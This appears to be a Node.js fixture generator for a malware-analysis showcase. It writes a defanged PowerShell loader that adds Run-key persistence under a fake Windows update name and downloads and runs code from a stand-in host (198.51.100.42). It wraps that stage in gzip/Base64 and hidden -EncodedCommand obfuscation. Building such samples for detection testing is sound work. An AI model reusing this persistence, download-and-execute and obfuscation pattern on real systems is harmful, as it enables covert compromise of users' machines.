import fs from "node:fs";
import path from "node:path";
import { gzipSync } from "node:zlib";
import { fileURLToPath } from "node:url";

const __dirname = path.dirname(fileURLToPath(import.meta.url));

// Safe, defanged Stage-2 PowerShell script (RFC-5737 TEST-NET-2 & RFC-2606 .invalid domain)
const stage2 = [
  "# Safe synthetic Stage-2 loader fixture for MAA showcase (defanged)",
  "$c2Url = 'http://198.51.100.42/stage2.ps1'",
  "$beacon = 'http://c2.example.invalid/checkin'",
  "$persistPath = \"$env:APPDATA\\Microsoft\\Windows\\svchost_update.ps1\"",
  "$regKey = 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'",
  "New-ItemProperty -Path $regKey -Name 'WindowsUpdateSvc' -Value \"powershell -w hidden -file $persistPath\" -PropertyType String -Force | Out-Null",
  "$wc = New-Object System.Net.WebClient",
  "$wc.Headers.Add('User-Agent', 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)')",
  "$data = $wc.DownloadString($c2Url)",
  "Invoke-Expression $data",
].join("\n");

// Layer 2: Gzip-compressed Base64 wrapped in FromBase64String
const gzippedB64 = gzipSync(Buffer.from(stage2, "utf8")).toString("base64");
const layer2 = `$raw = [System.Convert]::FromBase64String('${gzippedB64}'); $ms = New-Object IO.MemoryStream(,$raw); $gs = New-Object IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress); $sr = New-Object IO.StreamReader($gs); IEX ($sr.ReadToEnd())`;

// Layer 1: UTF-16LE Base64 -EncodedCommand
const encodedCmd = Buffer.from(layer2, "utf16le").toString("base64");
const outerLoader = `powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand ${encodedCmd}\n`;

fs.writeFileSync(path.join(__dirname, "payload.ps1"), outerLoader, "utf8");
console.log(`Wrote payload.ps1 (${outerLoader.length} bytes)`);
